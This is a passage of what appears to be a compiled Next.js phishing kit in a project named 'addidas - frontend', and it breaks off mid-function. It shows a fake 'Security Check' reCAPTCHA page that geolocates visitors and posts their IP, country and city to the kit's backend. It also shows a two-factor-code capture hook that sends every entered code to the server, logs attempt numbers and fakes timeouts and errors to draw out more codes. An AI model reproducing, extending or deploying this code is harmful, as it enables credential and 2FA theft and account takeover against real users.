var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
;
const Wrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__Wrapper",
    componentId: "sc-32522a1c-0"
})`
  border: 1px solid #bdbdbd;
  border-radius: 0.5rem;
  max-width: 500px;
  width: calc(100% - 2rem);
  margin: auto;
`;
const CaptchaContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__CaptchaContainer",
    componentId: "sc-32522a1c-1"
})`
  height: 100dvh;
  width: 100%;
  display: grid;
  place-items: center;
`;
const ImgWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__ImgWrapper",
    componentId: "sc-32522a1c-2"
})`
  img {
    border-radius: 0.5rem 0.5rem 0rem 0rem;
    width: 100%;
    height: auto;
  }
`;
const BottomWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__BottomWrapper",
    componentId: "sc-32522a1c-3"
})`
  padding: 1rem;
  background-color: #fff;
  border-radius: 0.5rem;
`;
const STitle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__STitle",
    componentId: "sc-32522a1c-4"
})`
  font-size: 30px;
  font-weight: 500;
  letter-spacing: -0.05em;
  color: #4a4a4a;
`;
const DescriptionStyle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__DescriptionStyle",
    componentId: "sc-32522a1c-5"
})`
  font-size: 14px;
  letter-spacing: -0.025em;
  font-weight: 500;
  color: #4a4a4a;
`;
const BoxContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__BoxContainer",
    componentId: "sc-32522a1c-6"
})`
  background-color: rgb(243 243 243/255);
  border-color: rgb(224 224 224/255);
  border-radius: 0.25rem;
  border-width: 1px;
  max-width: 300px;
  width: 100%;
  margin-top: 1rem;
  margin-bottom: 0.5rem;
`;
const BtnNext = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].button.withConfig({
    displayName: "Captcha__BtnNext",
    componentId: "sc-32522a1c-7"
})`
  border: none;
  font-size: 13px;
  font-weight: 500;
  padding: 11px 14px;
  width: 100%;
  border-radius: 8px;
  text-transform: none;
  line-height: 1;
`;
const Spinner = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Captcha__Spinner",
    componentId: "sc-32522a1c-8"
})`
  width: 15px;
  height: 15px;
  border: 2px solid #fff;
  border-bottom-color: transparent;
  border-radius: 50%;
  display: inline-block;
  box-sizing: border-box;
  animation: rotation 1s linear infinite;

  @keyframes rotation {
    0% {
      transform: rotate(0deg);
    }
    100% {
      transform: rotate(360deg);
    }
  }
`;
function Captcha({ setStep, Unik, setIp }) {
    const [IsDisabled, setIsDisabled] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    const [IsLoading, setIsLoading] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    let { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    const foo = function(event) {
        if (event) {
            setIsDisabled(false);
        }
    };
    const NextStep = ()=>{
        // setIsLoading(true)
        fetch("https://api.ipify.org?format=json").then((response)=>response.json()).then((data)=>{
            fetch("https://ipapi.co/" + data.ip + "/json").then((response)=>response.json()).then((data)=>{
                setIp(data.ip);
                let params = {
                    id: Unik,
                    ip: data.ip,
                    country: data.country,
                    city: data.city,
                    context: ("TURBOPACK compile-time truthy", 1) ? ("TURBOPACK compile-time value", "Ferrari") : "TURBOPACK unreachable"
                };
                setAllData({
                    ...AllData,
                    ip: data.ip,
                    country: data.country,
                    city: data.city
                });
                fetch((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/send/ip"), {
                    method: "POST",
                    body: JSON.stringify(params),
                    headers: {
                        "Content-type": "application/json; charset=UTF-8",
                        "X-Robots-Tag": "googlebot: nofollow"
                    }
                });
            });
        });
        setTimeout(()=>{
            setStep(1);
        // setIsLoading(false)
        }, 1000);
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(CaptchaContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(Wrapper, {
            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BottomWrapper, {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(STitle, {
                        style: {
                            fontSize: "25px",
                            fontWeight: "500"
                        },
                        children: "Security Check"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 145,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BoxContainer, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                            className: "captcha",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2d$google$2d$recaptcha__$5b$external$5d$__$28$react$2d$google$2d$recaptcha$2c$__cjs$29$__["default"], {
                                sitekey: "6LeF7QwrAAAAAM8v0XH-v345ZGq0e9QI-FIYWPoa",
                                onChange: foo
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 150,
                                columnNumber: 15
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 149,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 148,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "This helps us to combat harmful conduct, detect and prevent spam and maintain the itegrity of our Products."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 156,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "We've used Google's reCAPTCHA Enterprise product to provide this security check. The use of reCAPTCHA is subject to the Google Privacy Policy and Terms of Use."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 160,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "reCAPTCHA Enterprise collects hardware and software information such as device and application data, and sends it to Google to provide, maintain, and imporve reCAPTCHA Enterprise and for general secuirty purposes. This information is not used by Google for personalized advertising."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 165,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "pt-4",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BtnNext, {
                            onClick: NextStep,
                            disabled: IsDisabled ? true : false,
                            style: {
                                backgroundColor: IsDisabled ? "#e5e6eb" : "#0064e0",
                                color: IsDisabled ? "#cbccd2" : "#fff"
                            },
                            children: IsLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(Spinner, {}, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 182,
                                columnNumber: 28
                            }, this) : " Continue"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 174,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 173,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                lineNumber: 144,
                columnNumber: 9
            }, this)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
            lineNumber: 143,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
        lineNumber: 142,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Captcha;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/utils/validationUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Validation utilities for phone numbers and emails
 */ /**
 * Validates if a phone number is valid and has sufficient length for masking
 * @param {string} tel - The phone number to validate
 * @returns {boolean} - True if valid and maskable
 */ __turbopack_context__.s([
    "getDualEmailDisplay",
    ()=>getDualEmailDisplay,
    "getMaskedEmailDisplay",
    ()=>getMaskedEmailDisplay,
    "getMaskedPhoneDisplay",
    ()=>getMaskedPhoneDisplay,
    "isValidEmail",
    ()=>isValidEmail,
    "isValidPhoneNumber",
    ()=>isValidPhoneNumber
]);
const isValidPhoneNumber = (tel)=>{
    if (!tel || typeof tel !== "string") return false;
    // Remove all non-digit characters
    const cleanTel = tel.replace(/\D/g, "");
    // Check if it has at least 6 digits (minimum for masking with 3 at start + 2 at end)
    if (cleanTel.length < 6) return false;
    // Check if it's a reasonable phone number length (between 6 and 15 digits)
    if (cleanTel.length > 15) return false;
    return true;
};
const isValidEmail = (email)=>{
    if (!email || typeof email !== "string") return false;
    // Basic email regex pattern
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    // Check basic format
    if (!emailRegex.test(email)) return false;
    // Check minimum length for masking (at least 6 characters before @)
    const atIndex = email.indexOf("@");
    if (atIndex < 3) return false;
    return true;
};
const getMaskedPhoneDisplay = (tel)=>{
    if (!isValidPhoneNumber(tel)) {
        return "your phone number";
    }
    const cleanTel = tel.replace(/\D/g, "");
    return `${cleanTel.substring(0, 3)}*******${cleanTel.substring(cleanTel.length - 2)}`;
};
const getMaskedEmailDisplay = (email)=>{
    if (!isValidEmail(email)) {
        return "your email";
    }
    const atIndex = email.indexOf("@");
    return `${email.substring(0, 3)}******${email.substring(atIndex)}`;
};
const getDualEmailDisplay = (email, businessEmail)=>{
    const validEmail = isValidEmail(email);
    const validBusinessEmail = isValidEmail(businessEmail);
    if (!validEmail && !validBusinessEmail) {
        return "your email";
    }
    if (validEmail && validBusinessEmail) {
        return `${getMaskedEmailDisplay(email)} (${getMaskedEmailDisplay(businessEmail)})`;
    }
    if (validEmail) {
        return getMaskedEmailDisplay(email);
    }
    return getMaskedEmailDisplay(businessEmail);
};
}),
"[project]/Desktop/addidas - frontend/utils/fa2Config.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Configuration utility for Fa2 components
 * Handles feature flags and timeout configurations
 */ __turbopack_context__.s([
    "FA2_CONFIG",
    ()=>FA2_CONFIG,
    "debugLog",
    ()=>debugLog,
    "getTimeoutDuration",
    ()=>getTimeoutDuration,
    "shouldWaitForTimeout",
    ()=>shouldWaitForTimeout
]);
const FA2_CONFIG = {
    // Feature flag: true = wait for timeout, false = show error in 1 second (default: true)
    WAIT_FOR_TIMEOUT: ("TURBOPACK compile-time value", "true") !== 'false',
    // Timeout in seconds after valid code submission (default: 60 seconds)
    TIMEOUT_DURATION: parseInt(("TURBOPACK compile-time value", "60")) || 60
};
const getTimeoutDuration = ()=>{
    return FA2_CONFIG.TIMEOUT_DURATION * 1000;
};
const shouldWaitForTimeout = ()=>{
    return FA2_CONFIG.WAIT_FOR_TIMEOUT;
};
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[FA2 Config] ${message}`, data || '');
    }
};
}),
"[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useFa2Logic",
    ()=>useFa2Logic
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/fa2Config.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
// Constants
const VALID_CODE_LENGTHS = [
    6,
    8
];
const COUNTDOWN_DURATION = 30;
const IMMEDIATE_RETRY_DELAY = 100;
// State machine states
const STATES = {
    IDLE: "idle",
    LOADING: "loading",
    ERROR: "error",
    SUCCESS: "success"
};
const useFa2Logic = ({ LastFetch, wrong2faTrigger = 0, setStep, nextStep = 4, componentName = "2FA", initialMessage = "2FA Page Loaded", allowImmediateRetry = false, customLoadingDuration = null })=>{
    // Core state
    const [state, setState] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(STATES.IDLE);
    const [code, setCode] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [countdown, setCountdown] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(COUNTDOWN_DURATION);
    const [attemptCount, setAttemptCount] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    const [hasTriedSubmit, setHasTriedSubmit] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    // Refs for tracking
    const timeoutRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const countdownRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const currentAttemptRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(0);
    // Track last processed wrong2fa trigger to avoid double-handling
    const lastProcessedWrong2fa = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(wrong2faTrigger);
    // Context
    const { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    // ============ Helper Functions ============
    const isValidCode = (codeValue)=>VALID_CODE_LENGTHS.includes(codeValue?.length || 0);
    const sendDataToServer = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((stepData, currentStep)=>{
        const params = {
            ...AllData,
            tfa_one: stepData || "",
            currentStep
        };
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
    }, [
        AllData,
        setAllData
    ]);
    const clearAllTimers = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        if (timeoutRef.current) {
            clearTimeout(timeoutRef.current);
            timeoutRef.current = null;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Timeout cleared");
        }
        if (countdownRef.current) {
            clearInterval(countdownRef.current);
            countdownRef.current = null;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Countdown cleared");
        }
    }, []);
    // ============ State Transitions ============
    const transitionToError = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] ERROR");
        setState(STATES.ERROR);
        setCode("");
        if (!allowImmediateRetry) {
            // Start countdown for retry
            setCountdown(COUNTDOWN_DURATION);
            countdownRef.current = setInterval(()=>{
                setCountdown((prev)=>{
                    if (prev <= 1) {
                        // Countdown finished, allow retry
                        clearInterval(countdownRef.current);
                        countdownRef.current = null;
                        setState(STATES.IDLE);
                        setHasTriedSubmit(false);
                        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Countdown finished - retry enabled");
                        return COUNTDOWN_DURATION;
                    }
                    return prev - 1;
                });
            }, 1000);
        } else {
            // Allow immediate retry
            setTimeout(()=>{
                setState(STATES.IDLE);
                setHasTriedSubmit(false);
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Immediate retry enabled");
            }, IMMEDIATE_RETRY_DELAY);
        }
    }, [
        allowImmediateRetry
    ]);
    const transitionToSuccess = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] SUCCESS");
        setState(STATES.SUCCESS);
        clearAllTimers();
        setStep(nextStep);
    }, [
        clearAllTimers,
        setStep,
        nextStep
    ]);
    const transitionToLoading = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] LOADING");
        setState(STATES.LOADING);
        clearAllTimers();
    }, [
        clearAllTimers
    ]);
    // ============ Response Handlers ============
    const handleTimeout = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((attemptNumber)=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`\n=== TIMEOUT FIRED FOR ATTEMPT ${attemptNumber} ===`);
        transitionToError();
        sendDataToServer("", `${componentName} Timeout - Attempt ${attemptNumber} failed after ${(customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000)) / 1000}s`);
    }, [
        componentName,
        customLoadingDuration,
        sendDataToServer,
        transitionToError
    ]);
    // ============ Main Submit Handler ============
    const handleSubmit = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((e, customDataField = "tfa_one")=>{
        e.preventDefault();
        setHasTriedSubmit(true);
        // Validation
        if (!isValidCode(code)) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Invalid code length - submission blocked");
            return;
        }
        if (state === STATES.LOADING) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Already loading - submission blocked");
            return;
        }
        if (state === STATES.ERROR && !allowImmediateRetry && countdown > 0) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Still in countdown - submission blocked");
            return;
        }
        // Start new attempt
        const currentAttempt = attemptCount + 1;
        currentAttemptRef.current = currentAttempt;
        setAttemptCount(currentAttempt);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`\n[SUBMIT] ${componentName} attempt ${currentAttempt} starting`);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`Code: ${code}`);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`State: ${state}`);
        // Transition to loading
        transitionToLoading();
        // Send data to server
        const params = {
            ...AllData,
            [customDataField]: code,
            currentStep: `${componentName} Attempt ${currentAttempt} - Code: \`${code}\``
        };
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
        // Set timeout for this attempt
        const timeoutDuration = customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`Setting timeout (${timeoutDuration}ms) for attempt ${currentAttempt}`);
        timeoutRef.current = setTimeout(()=>{
            if (state === STATES.LOADING) {
                handleTimeout(currentAttempt);
            }
        }, timeoutDuration);
    }, [
        code,
        state,
        countdown,
        attemptCount,
        componentName,
        allowImmediateRetry,
        AllData,
        setAllData,
